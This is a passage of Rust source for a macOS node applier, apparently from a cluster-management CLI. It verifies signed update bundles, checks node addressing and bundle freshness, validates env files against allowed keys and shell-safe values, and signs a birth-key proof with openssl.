    ROOT_REFUSED.lock().map(|g| g.clone()).unwrap_or_default()
}

/// What a teardown's `tailscale logout` did, for the report.
static TEARDOWN_DETAIL: std::sync::Mutex<Option<String>> = std::sync::Mutex::new(None);

/// The tag `cluster verify` reads out of an apply report (`with_node_root_refusals`).
pub(crate) const ROOT_REFUSED_TAG: &str = "root-refused:";

/// The binary kinds this apply handled, as the Linux applier prints them in
/// its `applied:` summary: `<kind>` when the bytes were installed, and
/// `<kind>=unchanged` when the node already ran exactly those bytes and the
/// write was skipped. A different token on purpose: the controller's
/// whole-token lookup (`applier_applied`) for `<kind>` means "installed".
static BINARY_OUTCOMES: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

/// `<kind>=<sha256>` for each binary this apply left running, installed or
/// unchanged: the node's own statement of what it runs (the Linux applier's
/// `binary-sha:` line), which lets the controller leave an identical binary
/// out of the next bundle. Absent from an older CLI, which means "carry all".
static BINARY_SHAS: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

fn note_binary(kind: &str, unchanged: bool, bytes: &[u8]) {
    use sha2::{Digest, Sha256};
    if let Ok(mut g) = BINARY_OUTCOMES.lock() {
        g.retain(|t| t.split('=').next() != Some(kind));
        g.push(if unchanged { format!("{kind}=unchanged") } else { kind.to_string() });
    }
    if let Ok(mut g) = BINARY_SHAS.lock() {
        g.retain(|t| t.split('=').next() != Some(kind));
        g.push(format!("{kind}={}", hex::encode(Sha256::digest(bytes))));
    }
}

fn binary_shas() -> Vec<String> {
    BINARY_SHAS.lock().map(|g| g.clone()).unwrap_or_default()
}

/// `shas` plus the sha of every vendor CLI intact under `base` (a CLI this
/// bundle left out is still installed; omitting it never removes it).
fn with_installed_vendor_shas(mut shas: Vec<String>, base: &Path) -> Vec<String> {
    shas.extend(super::node_vendor::installed_cli_shas(base));
    shas
}

fn binary_outcomes() -> Vec<String> {
    BINARY_OUTCOMES.lock().map(|g| g.clone()).unwrap_or_default()
}

/// Append the binary summary to an apply report message as
/// ` applied: <tokens> binary-sha: <kind>=<sha256> …` (nothing when this
/// bundle carried no binary, so such a message is unchanged).
fn with_binary_summary(msg: String, tokens: &[String], shas: &[String]) -> String {
    if tokens.is_empty() {
        // A bundle that carried no binary still states what the node holds
        // (the vendor CLIs), so the controller's proof outlives it.
        if shas.is_empty() {
            return msg;
        }
        return format!("{msg} binary-sha: {}", shas.join(" "));
    }
    let mut m = format!("{msg} applied: {}", tokens.join(" "));
    if !shas.is_empty() {
        m.push_str(&format!(" binary-sha: {}", shas.join(" ")));
    }
    m
}

/// Is `path` already exactly these bytes with exactly this mode? True only on
/// positive proof: an absent, unreadable or empty file, an empty payload, or a
/// different mode all say "not the same", so the caller installs. Compares the
/// bytes themselves, not a version string.
fn installed_matches(path: &Path, want: &[u8], mode: u32) -> bool {
    use std::os::unix::fs::PermissionsExt;
    if want.is_empty() {
        return false;
    }
    let Ok(meta) = std::fs::metadata(path) else { return false };
    if !meta.is_file() || meta.permissions().mode() & 0o777 != mode {
        return false;
    }
    std::fs::read(path).is_ok_and(|have| have == want)
}

/// A digest of everything the agent LaunchDaemon loads at start: its TLS
/// material, env, runner, binary, the backend door leaves, the secret files
/// and the daemon plist. Equal before and after an apply means a restart would
/// load nothing new. An unreadable file digests as absent, which can only make
/// two digests differ less often than the truth; the caller also requires the
/// daemon to be loaded, so a wrongly equal digest never leaves it dead.
fn agent_inputs_fingerprint(base: &Path, plist: &Path) -> String {
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    let mut feed = |label: &str, p: &Path| {
        h.update(label.as_bytes());
        h.update([0]);
        match std::fs::read(p) {
            Ok(b) => { h.update([1]); h.update(Sha256::digest(&b)); }
            Err(_) => h.update([0]),
        }
    };
    for rel in ["pki/ca.crt", "pki/node.crt", "pki/node.key", "agent.env", "run-agent.sh", "bin/noo-node-agent"] {
        feed(rel, &base.join(rel));
    }
    // The directories whose members vary: service leaves and secret files.
    for dir in ["pki", "secrets"] {
        let mut names: Vec<String> = std::fs::read_dir(base.join(dir)).into_iter().flatten().flatten()
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|n| dir == "secrets" || n.starts_with("svc-"))
            .collect();
        names.sort();
        for n in names {
            feed(&format!("{dir}/{n}"), &base.join(dir).join(&n));
        }
    }
    feed("plist", plist);
    hex::encode(h.finalize())
}

/// The apply report message: `applied <verified-by …>` and, when root
/// binaries were refused, ` root-refused: noo-cli,noo-hostd`. Pure, so the
/// shape `cluster verify` parses is pinned.
fn apply_report_msg(verified: &str, refused: &[String]) -> String {
    let mut m = format!("applied {verified}").trim_end().to_string();
    if !refused.is_empty() {
        m.push_str(&format!(" {ROOT_REFUSED_TAG} {}", refused.join(",")));
    }
    m
}

/// The exit code an applier refusal names at its end (`… (77)`), so the Mac
/// reports the same code the Linux applier exits with; 1 when none.
fn trailing_code(e: &str) -> i64 {
    e.trim_end()
        .strip_suffix(')')
        .and_then(|r| r.rsplit_once('('))
        .and_then(|(_, n)| n.parse::<i64>().ok())
        .filter(|n| (64..=78).contains(n))
        .unwrap_or(1)
}

/// Is `p` safe for root to write into: absent, or a real directory (not a
/// symlink) owned by root and not group/other-writable.
fn root_dir_trustworthy(p: &Path) -> Result<(), String> {
    dir_trustworthy_for(p, 0)
}

/// `root_dir_trustworthy` with the owner as a parameter, so a test that is
/// not root can stand its own uid in for root's.
fn dir_trustworthy_for(p: &Path, owner: u32) -> Result<(), String> {
    use std::os::unix::fs::MetadataExt;
    match std::fs::symlink_metadata(p) {
        Err(_) => Ok(()),
        Ok(m) if m.file_type().is_symlink() || !m.is_dir() => {
            Err(format!("REFUSED — {} is not a plain directory; root does not write there (77)", p.display()))
        }
        Ok(m) if m.uid() != owner || m.mode() & 0o022 != 0 => Err(format!(
            "REFUSED — {} is not root-owned or is writable by others (uid {}, mode {:o}); root does not write there (77)",
            p.display(), m.uid(), m.mode() & 0o7777)),
        Ok(_) => Ok(()),
    }
}

/// May root EXECUTE `p`: a regular file (not a symlink), root-owned, not
/// group/other-writable, in a directory — and that directory's parent —
/// that pass `root_dir_trustworthy`. `/opt/homebrew/bin` (the user's) and a
/// Homebrew-owned `/usr/local/bin` fail it.
fn root_exec_trustworthy(p: &Path) -> Result<(), String> {
    use std::os::unix::fs::MetadataExt;
    let parent = p.parent().ok_or_else(|| format!("{}: no directory", p.display()))?;
    if !parent.exists() {
        return Err(format!("{} does not exist", parent.display()));
    }
    if let Some(gp) = parent.parent().filter(|g| !g.as_os_str().is_empty()) {
        root_dir_trustworthy(gp)?;
    }
    root_dir_trustworthy(parent)?;
    let m = std::fs::symlink_metadata(p).map_err(|e| format!("{}: {e}", p.display()))?;
    if !m.file_type().is_file() || m.uid() != 0 || m.mode() & 0o022 != 0 {
        return Err(format!(
            "REFUSED — {} is not a root-owned regular file nobody else can write; root does not run it (77)",
            p.display()
        ));
    }
    Ok(())
}

/// The keys `agent-env` is rendered with — `node-agent-go/deploy/
/// noo-node-agent.env.tmpl`, and the same list as `noo-apply.sh`'s
/// `AGENT_ENV_KEYS` (tests/test_apply_env_unit_shape.py pins all three).
const AGENT_ENV_KEYS: &[&str] = &[
    "NODE_ID", "NODE_IP", "NODE_TIER", "GPU_MODEL", "CONTROLLER_URL", "NATS_URL",
    "NOO_NODE_AGENT_TOKEN", "NOO_CLUSTER_SECRET", "NOO_PKI_DIR", "NOO_TLS_CA", "NOO_TLS_CERT",
    "NOO_TLS_KEY", "NOO_MTLS_NODES", "NODE_AGENT_BIND", "OLLAMA_URL", "NOO_SELF_NODE", "NOO_DATA_ROOT",
    "HF_CACHE_DIR", "MODELS_DIR", "OLLAMA_DATA_DIR", "NOO_MODEL_CACHE_URL", "PATH",
    "NOO_FORCE_GPU", "NOO_OLLAMA_GPU_COUNT", "NOO_IMAGE_PREFIX", "NOO_IMAGE_TAG",
    "NODE_AGENT_PORT", "LOG_LEVEL", "DOCKER_HOST",
];
/// Keys an older controller still renders: accepted, never acted on.
/// `NOO_CLUSTER_TOKEN_V1` (the deleted v1 cluster-token gate) is one: a bundle
/// staged by a controller that predates its removal still carries the line.
const AGENT_ENV_INERT_KEYS: &[&str] = &["NOO_APPLY_ACCEPT_CA_SIGNED", "NOO_CLUSTER_TOKEN_V1"];
/// The keys `harness-env` is rendered with (`noo-harness.env.tmpl`).
const HARNESS_ENV_KEYS: &[&str] = &[
    "NODE_ID", "NOO_GATEWAY_URL", "NATS_URL", "NATS_NODE_USER", "NATS_NODE_PASSWORD",
    "NOO_TLS_CA", "NOO_TLS_CERT", "NOO_TLS_KEY", "NOO_HARNESS_MODEL_URL",
    "NOO_NODE_AGENT_TOKEN", "NOO_CLUSTER_SECRET", "NOO_HARNESS_MODEL", "NOO_HARNESS_BACKEND",
    "NOO_HARNESS_MAX_TURNS", "RUST_LOG",
];
const AGENT_ENV_PATH: &str = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/lib/wsl/lib";
const AGENT_ENV_DOCKER_HOST: &str = "unix:///var/run/docker.sock";

/// `agent-env` / `harness-env` among the verified payloads, judged before
/// install.
fn env_payloads_ok(payloads: &Payloads) -> Result<(), String> {
    for (kind, keys, inert) in [
        ("agent-env", AGENT_ENV_KEYS, AGENT_ENV_INERT_KEYS),
        ("harness-env", HARNESS_ENV_KEYS, &[][..]),
    ] {
        if let Some(body) = payloads.get(kind) {
            env_payload_ok(&String::from_utf8_lossy(body), kind, keys, inert)?;
        }
    }
    Ok(())
}

/// An earlier release for the Mac: every line a comment, blank, or `KEY=value`
/// with a rendered KEY; PATH / DOCKER_HOST exactly the rendered values; and,
/// because the Mac runners `source` these files, a value that is nothing but
/// data to a shell — plain characters, `$HOME` as a prefix, or quoting as
/// `env_quote` writes it. `noo-apply.sh`'s `env_payload_ok` is the Linux twin.
fn env_payload_ok(body: &str, kind: &str, keys: &[&str], inert: &[&str]) -> Result<(), String> {
    let refuse = |why: String| {
        Err(format!("REFUSED {kind} — {why} (65)"))
    };
    for (i, raw) in body.lines().enumerate() {
        let n = i + 1;
        let line = raw.trim_end_matches('\r');
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let Some((k, v)) = line.split_once('=') else {
            return refuse(format!("line {n} is not KEY=value"));
        };
        if !keys.contains(&k) && !inert.contains(&k) {
            return refuse(format!("line {n} sets '{k}', which is not a key {kind} is rendered with"));
        }
        if !shell_inert_value(v) {
            return refuse(format!("line {n} ({k}) is not a plain or quoted value — a command substitution or shell syntax"));
        }
        if k == "PATH" && v != AGENT_ENV_PATH {
            return refuse("PATH is not the rendered value".into());
        }
        if k == "DOCKER_HOST" && v != AGENT_ENV_DOCKER_HOST {
            return refuse("DOCKER_HOST is not the local socket".into());
        }
        if k == "NOO_APPLY_ACCEPT_CA_SIGNED" && v != "0" {
            return refuse("NOO_APPLY_ACCEPT_CA_SIGNED may only say 0".into());
        }
        if k == "NOO_CLUSTER_TOKEN_V1" && !matches!(v, "" | "0" | "1") {
            return refuse("NOO_CLUSTER_TOKEN_V1 may only say 0, 1 or nothing".into());
        }
        if k == "NODE_AGENT_BIND" && !(v == "all" || v.bytes().all(|c| c.is_ascii_hexdigit() || b":.,".contains(&c))) {
            return refuse("NODE_AGENT_BIND may only be `all`, an address, or a comma list of addresses".into());
        }
    }
    Ok(())
}

/// Is `v` pure data to a POSIX shell that sources `K=v`? Unquoted: plain
/// characters, and `$` only as `$HOME`. Single-quoted: anything but `'`.
/// Double-quoted: `$` only as `$HOME`, specials only backslash-escaped.
fn shell_inert_value(v: &str) -> bool {
    let b = v.as_bytes();
    let home = |i: usize| b[i..].starts_with(b"$HOME") && !b.get(i + 5).is_some_and(|c| c.is_ascii_alphanumeric() || *c == b'_');
    let mut i = 0;
    while i < b.len() {
        match b[i] {
            b'\'' => match b[i + 1..].iter().position(|c| *c == b'\'') {
                Some(end) => i += end + 2,
                None => return false,
            },
            b'"' => {
                i += 1;
                loop {
                    match b.get(i) {
                        None => return false,
                        Some(b'"') => { i += 1; break; }
                        Some(b'\\') if matches!(b.get(i + 1), Some(b'"' | b'\\' | b'`' | b'$')) => i += 2,
                        Some(b'$') if home(i) => i += 5,
                        Some(b'$' | b'`' | b'\\') => return false,
                        Some(_) => i += 1,
                    }
                }
            }
            b'$' if home(i) => i += 5,
            // env_quote's `'\''` — an escaped quote between two quoted runs.
            b'\\' if b.get(i + 1) == Some(&b'\'') => i += 2,
            c if c.is_ascii_alphanumeric() || b"_@%+=:,./-".contains(&c) => i += 1,
            _ => return false,
        }
    }
    true
}

const KNOWN_KINDS: &[&str] = &[
    "ca.crt", "node.crt", "node.key", "agent-env", "agent-unit", "agent-binary",
    "teardown", "applier", "hostd-binary", "restart-backends", "host-telemetry",
    "cli-binary", "cli-user", "agent-plist", "run-agent", "fetcher",
    "nats-creds", "fleet-secrets", "signing-pub",
    // The harness over the rail: the gateway binary, its env,
    // and its unit (Linux) or LaunchDaemon + runner (darwin).
    "harness-binary", "harness-env", "harness-unit", "harness-plist", "run-harness",
    // A node's backend door leaves, one pair per door
    // service — `node_leaves::NODE_DOOR_LEAVES`.
    "svc-vllm.crt", "svc-vllm.key", "svc-llamacpp.crt", "svc-llamacpp.key",
    "svc-ollama.crt", "svc-ollama.key",
    "svc-reranker.crt", "svc-reranker.key",
    // i1182a: accepted for one release after TEI's removal; drop in 0.6.31
    // (0.6.30's controller no longer issues or packs it; a 0.6.29 controller's bundle still carries it.)
    "svc-tei.crt", "svc-tei.key",
    // The vendor CLIs a node carries, each with its manifest (i83 E1e;
    // `cluster_vendor::VENDOR_SLOTS`).
    "vendor-cli", "vendor-cli-manifest",
    "vendor-cli-2", "vendor-cli-2-manifest", "vendor-cli-3", "vendor-cli-3-manifest",
    // The release-signed lists root code is checked against (i908,
    // `crate::release_gate`): the CLI release's sha256sums.txt, its signature
    // and the version text it names; the stack lock + signature (Linux agent).
    "release-sums", "release-sums.sig", "release-version", "release-lock", "release-lock.sig",
    // i907: the Linux controller self-node's noo-netns-restore.service
    // parameters. Known so a bundle naming it is not refused; a Mac has no
    // systemd and its controller never stages it, so nothing reads it here.
    "netns-unit",
];

/// The HTTPS agent for the poller: trusts ONLY the cluster CA pinned at
/// enroll. No anchor → no fetch. There is no escape hatch.
///
/// There used to be one: a `controller-insecure` marker (the Linux lane's
/// `/etc/noo/controller-insecure`) that turned every poll into an unverified
/// request. It recorded that FIRST CONTACT had nothing to verify against —
/// a window that closes the instant the anchor lands, which on an enrolled
/// node is always, because the anchor is what noo-apply verifies bundles
/// against. Nothing removed the marker, so the exception outlived its reason
/// indefinitely; a later fix made the anchor win over it, and this removes
/// it. An enrolled node has the CA; one that does not is not enrolled, and
/// polling unverified would not fix that.
/// A birth-key proof for the provisioning pull lane.
///
/// The Linux poller signs the same string in `scripts/noo-fetch.sh`; the
/// gateway verifies both against the certificate it recorded at enrollment
/// (`gateway-rust/src/birth_proof.rs`). Keeping the shell and this in step is
/// the point of `the_two_pollers_sign_the_same_string` below.
///
/// openssl rather than a Rust RSA crate on purpose: the birth key is already
/// generated with the openssl every enrolled host has (`enroll.rs` shells to
/// it for `req -x509`), `openssl dgst -sha256 -sign` is exactly PKCS#1 v1.5
/// over SHA-256, and adding an RSA implementation to the CLI to re-derive a
/// signature it can already produce would be a new dependency for no new
/// capability.
///
/// Returns the `X-Noo-Birth-Proof` header value, `<ts>.<base64 sig>`.
pub(crate) fn birth_proof_message(purpose: &str, node: &str, sha: &str, ts: i64) -> String {
    format!("noo-bundle-{purpose}:{node}:{sha}:{ts}")
}

/// Build the proof, or say exactly why it could not be built.
///
/// This returned `Option<String>` and threw openssl's stderr at `/dev/null`.
/// Both were wrong, and the cost was a live misdiagnosis (host6,
/// 2026-09-12): five distinct failures — no key, no openssl, a closed pipe, a
/// non-zero exit, an empty signature — all collapsed into `None`, the caller
/// posted the report unsigned anyway, and the only surviving evidence was the
/// gateway saying `Missing` about a header the node never sent. Nothing on
/// either side could tell "this Mac has no key" from "openssl refused this
/// key", because the one process that knew had its stderr discarded.
///
/// So: a `Result`, one named variant per step, and openssl's own words
/// carried out with it.
fn birth_proof(base: &Path, purpose: &str, node: &str, sha: &str) -> Result<String, String> {
    let key = base.join("birth.key");
    if !key.is_file() {
        return Err(format!(
            "no birth key at {} — this Mac is not armed for the pull lane; re-run `noo enroll`",
            key.display()
        ));
    }
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_err(|e| format!("this Mac's clock is before the epoch ({e})"))?
        .as_secs() as i64;
    let msg = birth_proof_message(purpose, node, sha, ts);

    // FILES, not pipes — and this is the fix, not a style choice.
    //
    // The first cut piped the message in on stdin and read the signature off
    // stdout. Two doors away in this same file, `darwin_apply` signs nothing
    // but DECRYPTS with the very same key, on the very same Mac, using
    // `-in <file>` and `-out <file>` — and that call has always worked. When
    // the pipe version failed on host6 (2026-09-12) while the file version
    // succeeded inches away, the piping was the only structural difference
    // left: same binary, same PATH, same key, same process, same user.
    //
    // macOS ships LibreSSL as /usr/bin/openssl, not the OpenSSL the Linux
    // poller uses, so "it works on Linux" is not evidence about this lane —
    // and the Linux test below passes against the broken signer, which is
    // exactly how this shipped. Handing LibreSSL a file to read and a file to
    // write removes binary-on-a-pipe from the picture entirely rather than
    // betting on how it behaves.
    // PER CALL, not per process. Keyed on the pid alone, two signings in one
    // process share one directory — and `cleanup` below removes it on EVERY
    // exit path, so whichever finishes first deletes the other's `sig` out
    // from under openssl. The poller signs twice (`fetch` at the top of this
    // file, `apply` below), and the test binary runs four signings across
    // parallel threads: that is where it first showed, as
    // `the_darwin_signer_produces_a_verifiable_signature` failing with
    // "Can't open .../sig for writing" once in four runs.
    // Created afresh, 0700, under an unguessable name (i689: the old
    // `<pid>-<seq>` name was refused if pre-existing, but predictable, so
    // another user could pre-create it and block every signing).
    let work = crate::private_tmp::dir("noo-birth-proof")
        .map_err(|e| format!("could not make a signing work dir: {e}"))?;
    let msg_path = work.join("msg");
    let sig_path = work.join("sig");
    let cleanup = || {
        let _ = std::fs::remove_dir_all(&work);
    };
    if let Err(e) = std::fs::write(&msg_path, msg.as_bytes()) {
        cleanup();
        return Err(format!("could not stage the message to sign at {}: {e}", msg_path.display()));
    }
    // AS THE USER, wholly (H2 third review, L6): the key is the user's, and
    // a child forked while merely lowered would keep real uid 0.
    // stdout/stderr are captured, NOT null: this is the only thing that can
    // say WHY a signature was not produced; discarding it is why the live
    // failure could not be told apart from "this Mac has no key" without a
    // round trip.
    let out = lowered_output(
        Command::new(OPENSSL)
            .args(["dgst", "-sha256", "-sign"])
            .arg(&key)
            .arg("-out")
            .arg(&sig_path)
            .arg(&msg_path),
    );
    let out = match out {
        Ok(o) => o,
        Err(e) => {
            cleanup();
            return Err(format!("could not run openssl to sign with {}: {e}", key.display()));
        }
    };
    let err = String::from_utf8_lossy(&out.stderr).trim().to_string();
    if !out.status.success() {
        cleanup();
        return Err(format!(
            "`openssl dgst -sha256 -sign {}` failed ({}){}",
            key.display(),
            out.status,
            if err.is_empty() { " and said nothing".to_string() } else { format!(": {err}") }
        ));
    }
    let sig = match std::fs::read(&sig_path) {
        Ok(b) => b,
        Err(e) => {
            cleanup();
            return Err(format!(
                "openssl exited 0 but wrote no signature to {} ({e}){}",
                sig_path.display(),
                if err.is_empty() { String::new() } else { format!(": {err}") }
            ));
        }
    };
    cleanup();
    if sig.is_empty() {
        return Err(format!(
            "`openssl dgst -sha256 -sign {}` exited 0 and produced an EMPTY signature{}",
            key.display(),
            if err.is_empty() { String::new() } else { format!(": {err}") }
        ));
    }
    use base64::Engine as _;
    Ok(format!("{ts}.{}", base64::engine::general_purpose::STANDARD.encode(&sig)))
}

/// The deadline for the one bundle download (the other calls keep 60 s).
const BUNDLE_FETCH_TIMEOUT_SECS: u64 = 900;

fn pinned_agent(base: &Path) -> Result<ureq::Agent, String> {
    let anchor = base.join("pki/ca.crt");
    let tls = {
        let pem = std::fs::read(&anchor).map_err(|_| format!(
            "no CA trust anchor at {}/pki/ca.crt — re-run `noo enroll` (this CLI pins every fetch to the cluster CA)",
            base.display()))?;
        let cert = ureq::tls::Certificate::from_pem(&pem)
            .map_err(|e| format!("pki/ca.crt is not a PEM certificate: {e}"))?;
        ureq::tls::TlsConfig::builder()
            .root_certs(ureq::tls::RootCerts::Specific(std::sync::Arc::new(vec![cert])))
            .build()
    };
    Ok(ureq::Agent::config_builder()
        .http_status_as_error(false)
        .timeout_global(Some(std::time::Duration::from_secs(60)))
        .tls_config(tls)
        .build()
        .into())
}


/// How long a signed bundle stays applicable. A CA signature never
/// expires, so without a clock it cannot distinguish "the controller is
/// pushing this now" from "someone kept a copy of last month's". Bundles
/// are applied within seconds of being built; a day is generous.
const BUNDLE_MAX_AGE_SECS: i64 = 86_400;

/// The v2 manifest header: who the bundle is for, and when it was signed.
///
/// Called only AFTER the signature verifies — an unsigned header is just
/// an attacker's opinion. See `security_local::manifest_header` for why
/// the binding exists and `noo-apply.sh` §1a for the shell twin.
fn verify_header(manifest: &str, node: &str) -> Result<(), String> {
    let field = |name: &str| -> Option<String> {
        manifest
            .lines()
            .find_map(|l| l.strip_prefix(name))
            .map(|v| v.trim().to_string())
            .filter(|v| !v.is_empty())
    };
    if field("#noo-bundle").is_none() {
        return Err("this bundle has no #noo-bundle header — it predates bundles being addressed to a node, \
                    so it could be replayed onto any node at any time. Re-push from a current controller (77)"
            .into());
    }
    match field("#node") {
        Some(addressed) if addressed == node => {}
        Some(addressed) => {
            return Err(format!(
                "this bundle is addressed to '{addressed}' but this node is '{node}' — applying it would \
                 install another node's identity here; refusing (77)"
            ))
        }
        None => return Err("bundle header names no node — refusing (77)".into()),
    }
    let Some(issued) = field("#issued").and_then(|v| v.parse::<i64>().ok()) else {
        return Err("bundle header carries no #issued stamp — refusing (77)".into());
    };
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    let age = now - issued;
    if age > BUNDLE_MAX_AGE_SECS {
        return Err(format!(
            "this bundle was signed {age}s ago, past the {BUNDLE_MAX_AGE_SECS}s freshness window — \
             refusing a replay. Re-push from the controller, or fix this node's clock (77)"
        ));
    }
    // Five minutes of skew, then it is a wrong clock rather than a bundle.
    if age < -300 {
        return Err(format!(
            "this bundle claims to be signed {}s in the future — this node's clock or the controller's \
             is wrong; refusing (77)",
            -age
        ));
    }
    Ok(())
}

/// noo-apply.sh §1-2 in Rust: signature, header, allowlist, per-file
/// sha256. On success `files/` holds exactly the manifested kinds (extras
/// are removed).
///
/// `node` is this box's own persisted identity (`~/noomesh/node-name`),
/// never anything read out of the bundle: in a re-targeting attack the
/// bundle carries the victim's identity files too, so a check against the
/// bundle's own contents would only agree with itself.
/// Whether `verify_bundle` may install a bundled CLI over this one and ask
/// for a re-exec. The daemon allows it; a test never does, because the
/// install target is the real `/usr/local/bin/noo` of whatever runs the
/// test (the batch container runs as root, and did install a fixture).
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum SelfUpdate {
    Allowed,
    /// Only tests pass this: every daemon path allows the self-update.
    #[cfg_attr(not(test), allow(dead_code))]
    Never,
}

fn verify_bundle(stage: &Path, ca: &Path, node: &str, self_update: SelfUpdate) -> Result<(), String> {
    let manifest = stage.join("manifest");
    let sig = stage.join("manifest.sig");
    if !manifest.is_file() || !sig.is_file() {
        return Err("bundle lacks manifest/manifest.sig — refusing (65)".into());
    }
    if !ca.is_file() {
        return Err(format!("no CA trust anchor at {} — re-run `noo enroll` (77)", ca.display()));
    }
    // Derived OUTSIDE the stage: nothing the bundle carried can be this file.
    let keys = private_stage_dir("noo-verify-keys")?;
    let ca_pub = keys.join("ca.pub");
    let (c, o) = run(Command::new(OPENSSL).args(["x509", "-pubkey", "-noout", "-in", &ca.to_string_lossy()]));
    if c != 0 {
        let _ = std::fs::remove_dir_all(&keys);
        return Err(format!("could not read the CA public key: {o}"));
    }
    std::fs::write(&ca_pub, format!("{o}\n")).map_err(|e| format!("stage: {e}"))?;
    let r = verify_bundle_with(stage, ca, &ca_pub, node, self_update);
    let _ = std::fs::remove_dir_all(&keys);
    r
}

fn verify_bundle_with(stage: &Path, ca: &Path, ca_pub: &Path, node: &str, self_update: SelfUpdate) -> Result<(), String> {
    let manifest = stage.join("manifest");
    manifest_shape_ok(&std::fs::read(&manifest).map_err(|e| format!("manifest: {e}"))?)?;
    // The signing-key rule, noo-apply.sh §1 in Rust. Two arms:
    //   1. the fleet signing key this node already holds — the normal path;
    //   2. the CA, ONLY for a bundle carrying a signing-pub payload (the
    //      ROLLOVER), and only on first adoption (no signing.pub yet) or when
    //      the signing key this node holds countersigned it (`manifest.xsig*`).
    // The third arm — the CA unconditionally, behind
    // NOO_APPLY_ACCEPT_CA_SIGNED — is RETIRED: a CA-signed
    // bundle that is not a rollover is refused, whatever the variable says.
    let signing_pub = signing_pub_path(base_of(ca));
    // The kinds the SIGNED manifest names — never what is on disk.
    let kinds = manifest_kinds(&std::fs::read_to_string(&manifest).map_err(|e| format!("manifest: {e}"))?);
    let via = signature_lane(stage, &signing_pub, ca_pub, &kinds, &|pubkey, sigfile| {
        run(Command::new(OPENSSL).args([
            "dgst", "-sha256", "-verify", &pubkey.to_string_lossy(),
            "-signature", &sigfile.to_string_lossy(), &manifest.to_string_lossy(),
        ])).0 == 0
    })?;
    eprintln!("noo: bundle verified-by: {via}");
    record_verified(via, ca, &signing_pub);
    let text = std::fs::read_to_string(&manifest).map_err(|e| format!("manifest: {e}"))?;
    verify_header(&text, node)?;
    // A bundle that carries a CLI other than the one reading it is judged by
    // THAT CLI: install it and re-run this apply under it before a single
    // kind or env key is validated. Refusing first was a deadlock twice over:
    // host6 sat on noo-cli-v0.5.35 from the day `harness-binary` was added
    // (2026-09-19), refusing on every tick the very bundle that would have
    // taught it the kind; node-mac on noo-cli-v0.6.9 refused the 0.6.10 bundle
    // outright (2026-10-23) because its agent-env named `NODE_AGENT_BIND`,
    // a key its allow-list predated — and the unknown-kind trigger below
    // never fired, since every KIND was known.
    //
    // The Linux applier has never had this problem: `noo-apply.sh` installs
    // a bundled `applier` and re-execs on the SAME bundle before it validates
    // anything (§1b, NOO_APPLY_REEXEC guards the loop). This is that, for the
    // Mac's Rust applier.
    //
    // Safe at this point and not before: the manifest's SIGNATURE is already
    // verified above, so the sha this checks against is the controller's
    // own. Same discipline as the Linux lane — verify the payload against the
    // signed manifest, floor-check it, install, then re-run and let the NEW
    // binary decide. A same-bytes CLI, an unprivileged run, or the re-exec
    // pass itself all fall through to the validation below; so does a test,
    // which must never write the host's /usr/local/bin/noo.
    if self_update == SelfUpdate::Allowed {
        if let Some(rc) = self_update_and_reexec(&text, &stage.join("files"))? {
            return Err(rc);
        }
    }
    let mut named = std::collections::HashSet::new();
    for line in text.lines() {
        if line.starts_with('#') {
            continue; // header, consumed above
        }
        let mut it = line.split_whitespace();
        let (Some(sum), Some(kind)) = (it.next(), it.next()) else { continue };
        // An add-on workload door leaf (`svc-addon-<name>.crt|.key`) is judged
        // by shape, not listed: the set is open (node_leaves::addon_leaf_kind_ok).
        if !KNOWN_KINDS.contains(&kind) && !crate::commands::node_leaves::addon_leaf_kind_ok(kind) {
            // The self-update above already ran: reaching here means the
            // bundle's CLI IS this binary (or there is none), so the kind is
            // genuinely unknown to the newest CLI the controller has.
            return Err(format!("unknown kind '{kind}' — this CLI is older than the bundle; run `noo upgrade` (76)"));
        }
        let f = stage.join("files").join(kind);
        let bytes = std::fs::read(&f).map_err(|_| format!("manifest names '{kind}' but the bundle lacks it (65)"))?;
        let actual = {
            use sha2::{Digest, Sha256};
            hex::encode(Sha256::digest(&bytes))
        };
        if actual != sum {
            return Err(format!("sha256 mismatch for '{kind}' — refusing (74)"));
        }
        named.insert(kind.to_string());
    }
    if named.is_empty() {
        return Err("manifest names no files — refusing (65)".into());
    }
    // Anything unmanifested is unsigned: REFUSE the bundle (parity with
    // noo-apply.sh §2) rather than quietly dropping it.
    if let Ok(rd) = std::fs::read_dir(stage.join("files")) {
        for e in rd.flatten() {
            let name = e.file_name().to_string_lossy().to_string();
            if !named.contains(&name) {
                return Err(format!(
                    "REFUSED — the bundle carries files/{name}, which the signed manifest does not name (65)"
                ));
            }
        }
    }
    // No CR, no NUL in a text kind (parity with noo-apply.sh): a line hidden
    // behind either reaches whatever parses the file.
    for kind in TEXT_KINDS {
        if let Ok(b) = std::fs::read(stage.join("files").join(kind)) {
            if b.contains(&b'\r') || b.contains(&0) {
                return Err(format!("REFUSED {kind} — carries a carriage return or NUL byte (65)"));
            }
        }
    }
    // The downgrade floor: a CLI is this node's applier, so an older one
    // would re-open the lanes this one retired.
    if let Ok(cli) = std::fs::read(stage.join("files").join("cli-binary")) {
        let got = apply_generation_of(&cli);
        if got < APPLY_GENERATION {
            return Err(format!(
                "REFUSED — the bundle's CLI is applier generation {got}, older than this one \
                 ({APPLY_GENERATION}); installing it would re-open retired lanes (65)"
            ));
        }
    }
    Ok(())
}

/// `<base>/pki/signing.pub` from the `<base>/pki/ca.crt` the verifier was
/// handed — the two anchors live side by side, exactly as `$PKI/ca.crt` and
/// `$PKI/signing.pub` do on a Linux node.
fn signing_pub_path(pki: &Path) -> PathBuf {
    pki.join("signing.pub")
}

/// The directory the anchor lives in. `verify_bundle` takes the ca.crt path
/// rather than the base dir (it predates the signing key), and changing that
/// signature would touch every caller for no gain.
fn base_of(ca: &Path) -> &Path {
    ca.parent().unwrap_or(Path::new("."))
}

/// The lane a verified bundle came in on (`noo-apply.sh`'s
/// `bundle_signature_lane`, in Rust), or the refusal. `verify(pubkey, sig)`
/// checks `manifest` against one signature file, so the decision is testable
/// without the filesystem layout of a real node.
///
